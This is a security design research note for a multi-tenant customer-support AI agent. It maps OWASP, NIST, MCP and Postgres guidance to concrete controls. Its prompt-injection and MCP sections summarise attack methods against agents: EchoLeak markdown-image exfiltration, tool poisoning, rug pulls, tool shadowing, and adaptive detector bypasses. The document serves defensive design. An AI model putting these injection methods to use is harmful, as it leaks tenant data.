# 04 — Security and reliability findings (Phase 0 research)

Date checked for every source: **2026-12-19**. Research only; no code. Scope: single-agent, multi-tenant customer-support agent (Python, FastAPI, LangGraph with Postgres checkpointer and interrupt/resume approval, read tools for customers/tickets, a create-ticket tool, RAG over tenant documents via RAGFlow, an MCP client, PostgreSQL, Docker Compose on one VPS), inside a platform whose contracts are forced RLS on `app.tenant_id`, least-privilege DB role, and Keycloak JWTs via a BFF.

Marking: **[V]** = verified today against the cited source. **[U]** = not verified today (from background knowledge, a secondary source, or reasoning); treat as a hypothesis. Library versions come from the PyPI JSON API queried today.

Note on method: pages were read through a fetch tool that summarises with a small model, so short quotations are as that tool returned them; exact wording should be re-checked before being quoted in a formal document.

---

## (a) Findings per question

### Q1. OWASP LLM Top 10 and OWASP agentic work

- **[V]** There are now two editions that matter. The **2025** list (published 2024-11-17): LLM01 Prompt Injection, LLM02 Sensitive Information Disclosure, LLM03 Supply Chain, LLM04 Data and Model Poisoning, LLM05 Improper Output Handling, LLM06 Excessive Agency, LLM07 System Prompt Leakage, LLM08 Vector and Embedding Weaknesses, LLM09 Misinformation, LLM10 Unbounded Consumption.
- **[V]** A newer **"OWASP GenAI LLM Top 10 2026"** exists and is the current edition. The project README says it was published **2026-08-04** (the genai.owasp.org resource page shows 2026-08-03). Items per the README: **LLM01:2026 Prompt Injection, LLM02:2026 Sensitive Information Disclosure, LLM03:2026 Excessive Agency, LLM04:2026 Supply Chain, LLM05:2026 Data and Model Poisoning, LLM06:2026 Unbounded Consumption, LLM07:2026 Misinformation, LLM08:2026 Hidden Context Exposure, LLM09:2026 Vector and Embedding Weaknesses, LLM10:2026 Improper Output Handling.**
- **[U]** That "Hidden Context Exposure" is the renamed/broadened successor of 2025's "System Prompt Leakage" is my inference from the position and name; the README does not itemise the changes. The full 2026 PDF was not read.
- **[V]** **"OWASP Top 10 for Agentic Applications for 2026"**, published **2025-12-09**: ASI01 Agent Goal Hijack, ASI02 Tool Misuse, ASI03 Identity & Privilege Abuse, ASI04 Agentic Supply Chain Vulnerabilities, ASI05 Unexpected Code Execution, ASI06 Memory & Context Poisoning, ASI07 Insecure Inter-Agent Communication, ASI08 Cascading Failures, ASI09 Human-Agent Trust Exploitation, ASI10 Rogue Agents. (Names as on the OWASP announcement page; some secondary sources write ASI02 as "Tool Misuse & Exploitation" — exact PDF wording **[U]**.)
- **[V]** The earlier taxonomy is **"Agentic AI – Threats and Mitigations"**, v1.0, **2025-02-17**, OWASP Agentic Security Initiative; the announcement says a v1.1 was released alongside the Top 10.
- **[U]** A search summary mentioned a new OWASP "agent control standard" announced with the 2026 list; not read.

Mapping to controls (design proposals, not OWASP text):

| ID (2026 LLM list) | Control in this system |
|---|---|
| LLM01 Prompt Injection | Authorization decided in code, never by the model; tenant id from the verified token only; untrusted text (RAG chunks, ticket bodies, MCP results) delimited and labelled; write tools gated by human approval bound to the exact action; detector used as a logged signal only |
| LLM02 Sensitive Information Disclosure | RLS on every domain table; tools return only allow-listed fields; no cross-tenant retrieval (RAGFlow dataset id resolved server-side from tenant); PII redaction in logs/traces; output egress filter |
| LLM03 Excessive Agency | Three first-party tools only, two read-only; one write tool behind approval; no generic HTTP/SQL/code tool; MCP tools on a static allow-list; per-run step and tool-call caps |
| LLM04 Supply Chain | Pinned, hash-locked dependencies; pinned image digests; MCP servers pinned by URL and tool-definition hash; no auto-update |
| LLM05 Data and Model Poisoning | Document ingestion restricted to tenant admins, audited; retrieved content treated as data; provenance (document id, uploader) kept per chunk |
| LLM06 Unbounded Consumption | Per-tenant and per-user rate limits, token and cost budgets, max graph steps (`recursion_limit`), request and tool timeouts, concurrency cap |
| LLM07 Misinformation | Answers cite retrieved sources; "no source, no claim" instruction; eval set with groundedness checks; visible AI labelling |
| LLM08 Hidden Context Exposure | No secrets, credentials or authorization rules in prompts; assume the system prompt is public |
| LLM09 Vector and Embedding Weaknesses | Tenant-scoped datasets, tenant filter applied server-side and re-checked on results; no shared index without a mandatory filter |
| LLM10 Improper Output Handling | Model output never reaches SQL/shell/HTML unescaped; tool arguments validated by Pydantic schema; markdown rendered with images and external links restricted |

| ID (Agentic 2026) | Control |
|---|---|
| ASI01 Goal Hijack | Same as LLM01, plus reduced capability after untrusted content enters context |
| ASI02 Tool Misuse | Argument schemas, server-side re-authorization per call, approval for writes, per-tool rate limits |
| ASI03 Identity & Privilege Abuse | Agent acts with the caller's identity and tenant, never a super-user; no token passthrough to MCP; DB role without `BYPASSRLS` |
| ASI04 Agentic Supply Chain | MCP allow-list and definition pinning; dependency pinning |
| ASI05 Unexpected Code Execution | No code-execution tool; checkpoint deserialization kept on patched versions and allow-listed types |
| ASI06 Memory & Context Poisoning | No cross-thread long-term memory in v1; thread state scoped to tenant and user; no model-written "facts" reused across users |
| ASI07 Insecure Inter-Agent Communication | Not applicable (single agent); revisit if agents are added |
| ASI08 Cascading Failures | Timeouts, circuit breakers, step caps, bounded retries |
| ASI09 Human-Agent Trust Exploitation | Approval screen shows the exact structured action rendered by code, not model prose |
| ASI10 Rogue Agents | Kill switch (feature flag per tenant), audit trail, budget caps, alerting on anomalous tool volume |

### Q2. NIST AI RMF and the Generative AI Profile

- **[V]** NIST AI RMF 1.0 was published in early 2023 (NIST page wording; exact date 2023-01-26 is **[U]** from memory) and is "for voluntary use". Core functions: **GOVERN, MAP, MEASURE, MANAGE**.
- **[V]** **NIST AI 600-1**, "Artificial Intelligence Risk Management Framework: Generative Artificial Intelligence Profile", published **2024-07-26**: a cross-sectoral profile and companion resource to AI RMF 1.0, voluntary.
- **[U]** That AI 600-1 enumerates 12 GenAI risks (including confabulation, data privacy, information security, value chain) with suggested actions keyed to RMF subcategories — from memory; the PDF was not opened today.
- **[V, with a naming caveat]** The NIST AI RMF page today describes a **draft "RMF 2.0" released 2026-12-09**, "the first update to the 2023 AI RMF", comments due **2027-02-08**; a search summary says it keeps the four functions and 72 subcategories and is backward-compatible. The fetch tool and several secondary sources rendered its name as "SI (Super Intelligence) RMF 2.0". That naming is surprising and I could not open the draft itself, so **treat the title as unconfirmed**; the existence of a 2.0 draft in a comment period is what matters.
- Practical use (judgement): use it as a checklist vocabulary, not a compliance claim. Applicable parts for an engineering team: GOVERN (named owner, incident process, third-party/model-provider inventory), MAP (intended use, users, data categories, known failure modes — the threat list below), MEASURE (evals, red-team test set, monitoring of injection attempts and groundedness), MANAGE (risk register, rollback/kill switch, change log). **Do not write "NIST AI RMF compliant"**: it is voluntary, has no certification, and a 2.0 draft is open.

### Q3. Prompt-injection defence

Evidence:

- **[V]** "The Attacker Moves Second: Stronger Adaptive Attacks Bypass Defenses Against LLM Jailbreaks and Prompt Injections" (arXiv 2510.09023, 2025-10-10; authors from OpenAI, Anthropic, Google DeepMind, ETH Zurich incl. Nasr, Carlini, Tramèr; listed at USENIX Security '26): 12 recent defences bypassed, attack success above 90% for most under adaptive attack, although most had reported near-zero. Detail from search summary; PDF not read.
- **[V]** "Design Patterns for Securing LLM Agents against Prompt Injections" (arXiv 2506.08837, v1 2025-06-10, v3 2025-06-27; Beurer-Kellner … Tramèr, Volhejn). Six patterns: **Action-Selector, Plan-Then-Execute, LLM Map-Reduce, Dual LLM, Code-Then-Execute, Context-Minimization**. Core principle: once an agent has ingested untrusted input it must be constrained so that input cannot trigger consequential actions. (Pattern list via Simon Willison's summary, 2025-06-13.)
- **[V]** Simon Willison, "The lethal trifecta" (2025-06-16): access to private data + exposure to untrusted content + ability to externally communicate. He argues a 95% detection rate is a failing grade in security.
- **[V]** Google DeepMind **CaMeL**, "Defeating Prompt Injections by Design" (arXiv 2503.18813, 2025-03-24, v2 2025-06-24): control and data flow extracted from the trusted query; capabilities enforce policy at tool-call time; 77% of AgentDojo tasks with provable security vs 84% undefended.
- **[V]** Microsoft **spotlighting** (arXiv 2403.14720, 2024-03-20; Hines et al.): delimiting / datamarking / encoding to signal provenance; attack success from over 50% to under 2% on GPT-family models in their (non-adaptive) experiments. **[U]** It was not designed against adaptive attackers; the EchoLeak chain reportedly bypassed Microsoft's XPIA classifier.
- **[V]** Meta **"Agents Rule of Two"** (2025-10-31): within a session an agent must satisfy no more than two of [A] processes untrustworthy inputs, [B] has access to sensitive systems or private data, [C] can change state or communicate externally; if all three are needed, require human-in-the-loop approval or other reliable validation, or start a fresh context.
- **[V]** Anthropic, "Mitigating the risk of prompt injections in browser use" (2025-11-24): "No browser agent is immune to prompt injection"; about 1% (chart: 1.4%) attack success for Claude Opus 4.5 with safeguards against an adaptive best-of-N attacker with 100 attempts; a 1% rate is still meaningful risk. Layers: model training, classifiers on untrusted content, red teaming.
- **[V]** OpenAI, "Designing AI agents to resist prompt injection" (2026-03-11): treat it like social engineering; constrain impact even when the attack succeeds; source–sink analysis; confirm or block before transmitting sensitive data. OpenAI "Safety in building agents" guide: structured outputs between steps, human approval for tools, never let untrusted data directly drive behaviour (search summary; that guide's product is noted as being shut down 2026-11-30).
- **[V]** **EchoLeak, CVE-2025-32711** (M365 Copilot, disclosed June 2025, CVSS 9.3): zero-click exfiltration through auto-fetched markdown images via an allow-listed domain, bypassing the injection classifier and link redaction (arXiv 2509.10540 case study and press; the Aim Labs original was not read).

Derived v1 posture (judgement, consistent with all of the above):

1. **Authorization is deterministic and outside the model.** Tenant, user and role come from the verified JWT and are injected by code into every tool call; the model can never supply or change them. RLS is the backstop.
2. **By the Rule of Two this agent is [A]+[B]+[C]** (reads ticket text and documents, sees customer data, creates tickets). Therefore the one state-changing tool **must** have human approval. That is a requirement, not a nicety.
3. **Delimit and label untrusted content** (spotlighting-style) — cheap, helps, not a boundary.
4. **Capability reduction**: the tool set is small and fixed (action-selector-like); no tool can send data to an arbitrary destination; MCP tools are read-only in v1.
5. **Egress control**: the client must not auto-load images or follow model-emitted URLs; strip or allow-list markdown images/links server-side; CSP on the dashboard. The create-ticket tool is also an exfiltration sink (text the customer or another party may read), so the approver sees the full text.
6. **Detection as signal only.**

Detectors and PII tools:

- **[V]** **Llama Prompt Guard 2** (Meta; 86M on mDeBERTa-base, 22M on DeBERTa-xsmall; Llama 4 Community License; 512-token window; binary benign/malicious). Model-card numbers: AUC 0.998 / 0.995 English, recall at 1% FPR 97.5% / 88.7%, AgentDojo attack-prevention 81.2% / 78.4% at 3% utility loss. The card itself warns of adaptive attacks. It targets explicit override attempts; long inputs must be chunked. Usable as a logged signal on CPU. **[U]** Licence terms for commercial hosting need a legal read.
- **[V]** **LLM Guard (protectai/llm-guard) is archived**: read-only since **2026-07-09**, "no longer under active development or maintained", including its Hugging Face models. Last PyPI release 0.3.16 (2025-05-19), requires Python <3.13. **Do not adopt.**
- **[V]** **Presidio** has moved from Microsoft to the **Data Privacy Stack** organisation (docs at presidio.dataprivacystack.org; images at `ghcr.io/data-privacy-stack/presidio-*`; the old `mcr.microsoft.com` images are no longer updated). `presidio-analyzer` 2.2.366 (2026-10-27), Python 3.11–3.14. Default engine spaCy with `en_core_web_lg`; transformers and Stanza are optional. **[U]** Footprint: `en_core_web_lg` is several hundred MB on disk and loaded in RAM — from memory, not measured. A regex-only configuration (emails, phones, card numbers) is the low-footprint option for log redaction.

### Q4. MCP threats

- **[V]** Current protocol version referenced by the spec site is **2026-07-28** (a `draft` also exists). Notable: MCP is now **stateless** with no protocol-level sessions; Dynamic Client Registration is **deprecated** as of 2026-07-28. Python SDK `mcp` is at **2.4.0** (2026-12-18).
- **[V]** Spec "Security Best Practices" (2026-07-28) covers: Confused Deputy (proxy with static client id; MUST implement per-client consent, exact redirect-URI match, single-use `state`), **Token Passthrough** ("MCP servers MUST NOT accept any tokens that were not explicitly issued for the MCP server"; audience validation per RFC 9068), **SSRF** during OAuth metadata discovery (clients SHOULD require HTTPS, block private/link-local ranges, validate redirects, consider an egress proxy), **State Handle Hijacking** (handles are not authentication; bind to the authenticated user), Local MCP Server Compromise, OAuth authorization-URL validation (reject `javascript:` etc.), stdio proxy risks, Mix-Up attacks, localhost redirect impersonation, Scope Minimization.
- **[V]** Spec "Tools" page: "there SHOULD always be a human in the loop with the ability to deny tool invocations"; "clients MUST consider tool annotations to be untrusted unless they come from trusted servers"; clients SHOULD validate tool results before passing them to the LLM, implement timeouts, and log tool usage; tool names are only unique per server and aggregating clients SHOULD disambiguate (e.g. prefix).
- **[V]** Invariant Labs, "MCP Security Notification: Tool Poisoning Attacks" (2025-04-01): **tool poisoning** (hidden instructions in tool descriptions), **rug pull** (description changed after approval), **tool shadowing** (one server's description alters use of another server's tool, without being called). Mitigations proposed: show descriptions, pin tools by hash, cross-server data-flow boundaries.
- Mitigations for this system (judgement): static allow-list of MCP servers per deployment (not tenant-supplied in v1); snapshot and hash each tool definition at approval time and refuse on change (ignore `tools/list_changed` until re-approved); namespace tool names by server; expose only allow-listed tools to the model; treat descriptions and results as untrusted text; MCP tools read-only in v1; never forward the user's Keycloak token — use a credential issued for that MCP server; outbound calls only to allow-listed hosts over HTTPS; timeouts and result-size caps; audit every call.

### Q5. Tenant isolation in PostgreSQL and the LangGraph checkpointer

- **[V]** PostgreSQL docs (current = 19): table owners bypass RLS unless `ALTER TABLE ... FORCE ROW LEVEL SECURITY`; superusers and `BYPASSRLS` roles always bypass; no policy means default-deny; a policy's `USING` is also used as `WITH CHECK` unless one is given; **unique/primary-key/foreign-key checks bypass RLS** (covert channel); `TRUNCATE` and `REFERENCES` are not subject to RLS.
- **[V]** `current_setting(name, true)` returns NULL when the setting is absent instead of erroring; `set_config(name, value, true)` applies only for the current transaction (equivalent to `SET LOCAL`), `false` for the session.
- **[U]** Consequences (reasoning): with `missing_ok` a missing tenant yields NULL, the comparison is not true, and no rows are visible — fail closed. A session-level `SET` on a pooled connection leaks the tenant to the next borrower; `SET LOCAL` outside a transaction has no effect. So: always `set_config('app.tenant_id', $1, true)` inside an explicit transaction, parameterised.
- **[V]** PgBouncer features table: session-level `SET/RESET` is "Never" supported in transaction pooling; protocol-level prepared statements are supported when `max_prepared_statements` is non-zero (latest listed release 1.26.2). The page does not mention `SET LOCAL`; **[U]** it is transaction-scoped and therefore compatible. On one VPS an in-process psycopg pool is enough; PgBouncer is not needed.
- **[V]** LangGraph Postgres checkpointer schema (`langgraph-checkpoint-postgres` 3.3.0, 2026-12-10; source `base.py`): tables `checkpoint_migrations`, `checkpoints` (PK `thread_id, checkpoint_ns, checkpoint_id`), `checkpoint_blobs`, `checkpoint_writes`. **No `tenant_id` column.** Migrations include `CREATE INDEX CONCURRENTLY`, and `setup()` performs DDL.
- **[V]** LangGraph docs: keep `thread_id` under 255 characters.
- **[V]** Deserialization advisories: **CVE-2025-64439 / GHSA-wwqv-p2pp-99h5** (RCE in `JsonPlusSerializer` "json" mode, fixed in `langgraph-checkpoint` 3.0.0 with a constructor allow-list) and **CVE-2026-48775 / GHSA-fjqc-hq36-qh5p** (unsafe deserialization on checkpoint load; needs write access to stored data; reported against the SQLite saver). Patched version of the second **[U]**. Implication: **write access to checkpoint rows is code execution in the API process**, so these tables are a high-value asset.
- Conflict with platform contracts: (1) checkpoint tables violate "every table carries `tenant_id` with forced RLS"; (2) `setup()` needs DDL, which belongs to `platform-db`, not a service. Both must be resolved with the platform owner.
- Options:
  - **A. Server-minted opaque thread ids plus an RLS-protected mapping table (recommended).** `agent_thread(id uuid, tenant_id, user_id, …)` under forced RLS. The API never accepts a raw `thread_id`; it looks the thread up through RLS (so another tenant's id is simply not found) and only then calls the graph. Checkpoint tables live in a separate schema reachable only by the service role. Isolation of checkpoints is then enforced by application code — one choke-point function, tested.
  - **B. Add RLS to the checkpoint tables** through a policy `thread_id IN (SELECT id FROM agent_thread)` (the mapping table's own RLS does the tenant filtering) or by a migration adding `tenant_id DEFAULT current_setting('app.tenant_id')`. Satisfies the contract literally and gives defence in depth. **[U]** Requires the checkpointer's connection to run inside a transaction with `app.tenant_id` set (the saver takes a connection/pool; whether every internal statement stays in that transaction, and whether library migrations stay compatible with an altered table, is untested). Needs a spike.
  - **C. Tenant-prefixed thread id (`<tenant>:<uuid>`) verified server-side.** Simplest; relies entirely on application checks and leaks the tenant id into keys. Acceptable only combined with A's lookup.
  - Recommendation: **A now, spike B**; the DDL is delivered as a `platform-db` migration copied from the pinned library version, and the service never calls `setup()` in production.
- **[U]** Checkpoints contain conversation content and tool results (PII). LangGraph offers an encrypted serializer; I could not confirm the current API in today's docs.

### Q6. Approval integrity, idempotency, outbox, replay

- **[V]** LangGraph interrupts: on resume the **node restarts from the beginning** — "any code that ran before the interrupt will execute again"; side effects before an interrupt should be idempotent or moved after it/into a separate node; do not wrap `interrupt` in a bare `try/except`; multiple interrupts are matched **by index**, so order must be deterministic; a durable checkpointer and a `thread_id` are required; `Command(resume=...)` is the only `Command` meant as input.
- **[U]** LangGraph durability modes (`exit`/`async`/`sync`) and task-level replay semantics: not found in the pages fetched today.
- **[V]** IETF **`draft-ietf-httpapi-idempotency-key-header-09`**, dated 2026-11-21, expires 2027-05-25, Standards Track, datatracker state "I-D Exists", WG document. **Still an Internet-Draft, not an RFC.** Implement the widely used behaviour without claiming standard conformance.
- Design conclusions (judgement; standard practice, not sourced to one document):
  - **Approval record**: `approval(id, tenant_id, thread_id, action_hash, action_json, requested_by, status, reviewer_id, decided_at, expires_at, consumed_at)`. `action_hash = SHA-256(canonical JSON of {tool, arguments, tenant_id, thread_id, checkpoint_id})`. The reviewer is shown `action_json` rendered by code.
  - **On resume**: verify the reviewer's JWT, role and tenant; reviewer may not be the requester if four-eyes is required; status pending; not expired; recompute the hash from what will actually execute and compare; then `UPDATE ... SET consumed_at = now() WHERE id = $1 AND consumed_at IS NULL` in the same transaction as the write — zero rows means replay, reject. Editing an action creates a new approval.
  - **Re-validate at execution**: authorization and the target's existence are checked again when the tool runs, not only when approval was requested (time-of-check/time-of-use).
  - **Idempotency for the tool's side effect**: key = approval id (or hash of thread id + tool-call id); a unique constraint `(tenant_id, idempotency_key)` on the ticket write, in the same transaction as consuming the approval. Because tickets live in the same PostgreSQL, **this single transaction is genuinely atomic and no outbox is needed for it**.
  - **API POSTs**: accept `Idempotency-Key`; store `(tenant_id, key, request_hash, status, response)` with a unique constraint; same key with a different body returns 422; in-flight duplicate returns 409; expire after about 24 h.
  - **Transactional outbox**: only when a side effect leaves the database (NATS event, email, an MCP write). Write the outbox row in the business transaction; a relay publishes with at-least-once delivery; consumers deduplicate. "Exactly once" is at-least-once plus idempotent consumers.
  - **Durable-execution replay hazards**: LLM calls, clocks and random ids are non-deterministic and re-run on replay; anything that has an effect or a cost must be in its own node after the interrupt and keyed by an idempotency key. Never loop on `interrupt()` inside one node.

### Q7. Reliability libraries and patterns

Versions verified on PyPI today **[V]**:

| Concern | Library | Latest | Status |
|---|---|---|---|
| Retry/backoff | `tenacity` | 9.2.1 (2026-10-07) | Alive |
| Retry/backoff | `stamina` | 26.2.0 (2026-11-15) | Alive; opinionated wrapper over tenacity (**[U]** on the wrapper detail) |
| Circuit breaker | `pybreaker` | 1.4.1 (2025-09-21) | Alive, slow cadence; **[U]** async support is limited |
| Circuit breaker | `aiobreaker` | 1.2.0 (2021-05-17) | **Dead** — no release in 5+ years |
| Circuit breaker | `purgatory` | 3.0.2 (2026-11-11) | Alive; asyncio-native (**[U]** on feature detail) |
| Circuit breaker | `circuitbreaker` | 2.3.0 (2026-12-15) | Alive |
| Timeouts/cancellation | `anyio` | 4.16.0 (2026-11-01) | Alive; stdlib `asyncio.timeout()` also suffices |
| Rate limit | `slowapi` | 0.1.10 (2026-06-13) | Low activity: previous release 2024-02; 57 open issues / 67 open PRs; no WebSocket support; `request` must be declared |
| Rate limit | `limits` | 5.8.0 (2026-02-05) | Alive (the engine under slowapi) |
| Rate limit | `fastapi-limiter` | 0.2.0 (2026-02-06) | Sporadic releases |
| Concurrency | `aiolimiter` | 1.3.0 (2026-09-07) | Alive |
| SSE | `sse-starlette` | 4.0.1 (2026-12-15) | Alive; 4.0 is days old — pin and read the changelog |
| Server | `uvicorn` | 0.58.0 (2026-12-16) | Alive |
| JWT | `PyJWT` | 2.15.1 (2026-09-28) | Alive |
| JWT/JOSE | `joserfc` | 1.8.0 (2026-11-03) | Alive |
| OAuth/JOSE | `Authlib` | 1.9.12 (2026-12-16) | Alive |
| JWT | `python-jose` | 3.5.0 (2025-05-28) | No release in ~19 months; 99 open issues, 31 open PRs |
| Framework | `langgraph` | 1.3.5 (2026-12-18) | Fast cadence — pin exactly |
| DB driver | `psycopg` | 3.3.10 (2026-12-08) | Alive |

Patterns (judgement unless marked):

- Retries only on idempotent calls and only on transient errors; exponential backoff with jitter; a total deadline, not just an attempt count; **never retry a write without an idempotency key**. Do not stack SDK retries, tenacity retries and graph-level retries multiplicatively.
- Circuit breaker around the LLM provider, RAGFlow and each MCP server. In-process state is per instance; that is acceptable for a breaker (it is an optimisation, not shared truth) and should be stated against the platform's statelessness rule.
- Timeouts: every outbound call has connect and read timeouts; a whole-request deadline via `asyncio.timeout`/`anyio.fail_after`; cancellation must propagate to the graph run.
- Rate limiting: per-IP/coarse limit at **Traefik** (already the gateway); per-tenant and per-user token budgets in the application, stored in **PostgreSQL or Valkey** so they survive restarts and are shared across instances. slowapi's default in-memory store breaks the statelessness contract; given its maintenance state, prefer `limits` directly with a shared store, or a small Postgres counter table.
- Backpressure: an `asyncio.Semaphore`/`anyio.CapacityLimiter` on concurrent agent runs; return 429 with `Retry-After` when full; size the DB pool below PostgreSQL `max_connections` and remember the checkpointer uses connections too.
- **[V]** SSE shutdown (`sse-starlette` README): generators are cancelled immediately on shutdown by default; cooperative shutdown is opt-in via `shutdown_event` and `shutdown_grace_period`, which must be shorter than uvicorn's `--timeout-graceful-shutdown`; `ping` default 15 s; `send_timeout` detects dead connections. Design: on SIGTERM stop accepting, emit a final "reconnect" event, let the client resume from the checkpoint by thread id; Docker `stop_grace_period` longer than uvicorn's timeout.
- Dead-letter without a broker: a Postgres job/outbox table with `attempts`, `next_attempt_at`, `last_error`, `status in (pending, done, dead)`; workers claim with `SELECT ... FOR UPDATE SKIP LOCKED`; after N attempts mark `dead` and alert; an admin endpoint to requeue. (The platform does run NATS JetStream; using it is a platform decision outside this file.)

### Q8. API auth, audit, secrets, retention, backup

- **[V]** FastAPI's own JWT tutorial now uses **PyJWT** (and `pwdlib[argon2]`), not python-jose.
- JWT validation (judgement, standard practice): fetch JWKS from the realm's `/protocol/openid-connect/certs` with `PyJWT`'s `PyJWKClient` (cached; refetch on unknown `kid`, rate-limited); **pin the algorithm list to `["RS256"]`** (never take it from the token header); verify `iss` exactly, `aud` contains this API's client id, `exp`/`nbf` with small leeway; require `sub` and the tenant claim. `PyJWKClient` is synchronous — warm it at startup and call it off the event loop, or use `joserfc`/`Authlib` with an async HTTP client. `joserfc` is the alternative if JWE or stricter RFC handling is needed.
- **[V]** Keycloak docs are at version 26.8.3 and have an "Audience support" section. **[U]** Its text was not reachable (page truncated): from background knowledge, `aud` is not populated for a resource server unless an audience mapper or client-role-based audience resolution is configured. **Confirm on the realm before relying on `aud` checks.**
- **[U]** Who calls this API: by the platform contract browsers go through the BFF, which holds tokens server-side and proxies with a bearer token. The agent API should therefore accept only tokens whose audience is itself, issued to the BFF's flow, and should not be routable from the public host except via the BFF path. Needs confirmation with the BFF owner.
- Roles: map Keycloak realm/client roles (`realm_access.roles`, `resource_access.<client>.roles`) to a small fixed set (`agent:use`, `agent:approve`, `agent:admin`) in one dependency; the tenant claim is the only source of `app.tenant_id`. Cross-tenant operator endpoints are a separate role and a separate DB path, audited.
- Service-to-service: Keycloak **client-credentials** tokens with their own audience; for calls made on behalf of a user, forward the user identity as verified claims in a token meant for the callee (token exchange), not the original token. Network position inside `platform-local` is not authentication.
- Audit log (judgement): append-only table, `INSERT`-only grant for the service role (no `UPDATE`/`DELETE`), RLS for tenant reads. Record: time, tenant, actor (user id or service), action, target type/id, thread id, tool name, **argument hash and redacted arguments**, approval id, outcome, request id, source IP, model and prompt version. Do not store raw prompts or PII in the audit row. Tamper evidence, in order of cost: (1) grants only; (2) a per-tenant hash chain (`row_hash = H(prev_hash || row)`) verified by a scheduled job; (3) periodic export of the chain head to off-box, write-once storage. (1)+(3) is proportionate for v1.
- **[V]** Docker Compose secrets: mounted as files at `/run/secrets/<name>`, granted per service; Docker's stated reason is that environment variables are visible to all processes and leak into logs. **[U]** In plain Compose (no Swarm) a file-sourced secret is an unencrypted file on the host, bind-mounted — it protects against `docker inspect`/env leakage, not against host compromise. Proportionate: secrets as root-owned `0400` files outside the repository, mounted via Compose `secrets:`; if they must be in git, encrypt with **SOPS + age** and decrypt at deploy (versions not checked today). The platform's git-ignored `.env` convention stays for non-secret configuration.
- **[V]** GDPR Art. 17(1) gives the right to erasure; Art. 17(3)(b) (legal obligation) and (e) (legal claims) are exceptions. Design (judgement, not legal advice): keep the audit log free of personal content — pseudonymous ids and hashes only — so that deleting the subject's rows elsewhere (customers, tickets, checkpoints, RAG documents and their chunks in RAGFlow) leaves an audit trail that no longer identifies them; define retention per data class; checkpoint rows need an explicit pruning job (**[V]** LangGraph docs flag unbounded checkpoint growth); erasure must also cover backups by expiry, so backup retention is part of the erasure answer.
- Backups: **[V]** pgBackRest was announced unmaintained on 2026-04-27, then rescued — "pgBackRest will continue!" (2026-05-18) under a sponsor coalition; latest release **2.60.1 (2026-11-16)**. Usable, with a noted bus-factor risk. **[U]** WAL-G status not checked. Proportionate for one VPS (judgement): nightly `pg_dump -Fc` of each database, encrypted, copied off the server, plus a **scheduled automated restore into a scratch container with a row-count/smoke query** — an unrestored backup is unverified. Add pgBackRest (WAL archiving, point-in-time recovery) only when the acceptable data loss drops below 24 hours. Backups are owned by `platform-db`/`platform-infra`, not this service.

---

## (b) Design implications — concrete controls

1. **Identity and tenant come only from the verified JWT**; one FastAPI dependency produces `Principal(tenant_id, user_id, roles)`. No request body, header, tool argument or model output can set the tenant.
2. **One DB access path**: a context manager that opens a transaction and runs `set_config('app.tenant_id', $1, true)` before any statement. Connect as `platform_app` (no `BYPASSRLS`, not owner). No session-level `SET`.
3. **Threads**: server-minted UUID in an RLS-protected `agent_thread` table; every API call resolves the thread through RLS before touching the checkpointer. Checkpoint tables in their own schema; DDL delivered by `platform-db`; spike RLS on them. Raise both contract conflicts with the platform owner.
4. **Pin `langgraph`, `langgraph-checkpoint` (≥ 3.0.0) and `langgraph-checkpoint-postgres` exactly**; subscribe to their security advisories; treat write access to checkpoint tables as code execution.
5. **Tools**: fixed registry of three first-party tools; Pydantic argument schemas; each tool re-authorizes and queries through the RLS path; results are field-allow-listed and size-capped.
6. **Create-ticket requires approval** (Rule of Two). Approval is bound to a hash of the exact action, tenant, thread and checkpoint; single-use; expiring; reviewer role and tenant re-checked on resume; consumed in the same transaction as the write, which also carries a unique idempotency key.
7. **Graph shape**: side effects only in nodes after the interrupt; one `interrupt()` per node; no bare `try/except` around it; `recursion_limit` and a tool-call budget per run.
8. **Untrusted content** (RAG chunks, ticket text, customer messages, MCP descriptions and results) is wrapped in labelled delimiters and never concatenated into the system prompt. The system prompt holds no secrets.
9. **Output/egress**: strip or allow-list markdown images and links before sending to the client; dashboard does not auto-fetch remote images; CSP `img-src` restricted. No tool takes an arbitrary URL.
10. **MCP**: static server allow-list; tool definitions pinned by hash, change means disable until re-approved; names namespaced per server; read-only in v1; a credential issued for that server (no passthrough of the user's token); HTTPS and host allow-list; timeout and size cap; every call audited.
11. **RAG**: the RAGFlow dataset id is looked up from the tenant server-side; results are re-checked to belong to that tenant's dataset before use; RAGFlow is not exposed through the gateway. (RAGFlow's own multi-tenancy guarantees were **not researched** here.)
12. **Detectors**: optional Llama Prompt Guard 2 (22M) as a logged, non-blocking signal after a licence check; no LLM Guard; Presidio only if PII redaction beyond regex is required, sized deliberately.
13. **Limits**: Traefik coarse rate limit; per-tenant/user token and cost budgets in Postgres or Valkey; concurrency semaphore with 429 + `Retry-After`; timeouts on every outbound call plus a request deadline.
14. **Resilience**: tenacity or stamina for idempotent calls only; a breaker (purgatory or pybreaker) per upstream; degraded answers when RAG or MCP is down; no aiobreaker.
15. **API idempotency**: `Idempotency-Key` on POSTs that start runs or record decisions, stored with a request hash and unique per tenant. Described as "following the IETF draft", not as a standard.
16. **Streaming**: sse-starlette with `shutdown_event`, `shutdown_grace_period` < uvicorn graceful timeout < Compose `stop_grace_period`; clients resume by thread id.
17. **Audit**: insert-only table with RLS, hashed/redacted arguments, daily chain-head export off-box.
18. **Secrets**: Compose `secrets:` files, root-only on the host; nothing secret in images, prompts, logs or the repository; SOPS+age if stored in git.
19. **Logging/tracing**: redact PII and tokens; never log the `Authorization` header, prompts with customer data at info level, or checkpoint payloads.
20. **Operations**: per-tenant kill switch; alert on approval rejections, detector hits, breaker opens, budget exhaustion and RLS-denied queries; nightly dump plus automated restore test owned by the platform.
21. **Claims discipline**: say "mapped to OWASP LLM Top 10 2026 / Agentic Top 10 2026 and informed by NIST AI RMF"; never "compliant" or "prompt-injection proof".

---

## (c) Threat list (STRIDE-style)

**Assets.** A1 tenant customer and ticket data; A2 tenant documents and embeddings in RAGFlow; A3 conversation state/checkpoints; A4 credentials (DB, LLM key, Keycloak client secret, MCP credentials); A5 audit log; A6 ability to create tickets; A7 LLM spend and availability; A8 approval decisions.

**Trust boundaries.** B1 browser → BFF → gateway → agent API; B2 agent API → PostgreSQL (role + RLS); B3 agent code → LLM provider (data leaves the VPS); B4 untrusted content → model context (documents, ticket text, customer messages, MCP output); B5 agent → RAGFlow; B6 agent → MCP servers; B7 reviewer → approval endpoint; B8 host/Compose → containers and secret files; B9 server → backups off-box.

| # | STRIDE | Threat | Mitigation | How it is tested |
|---|---|---|---|---|
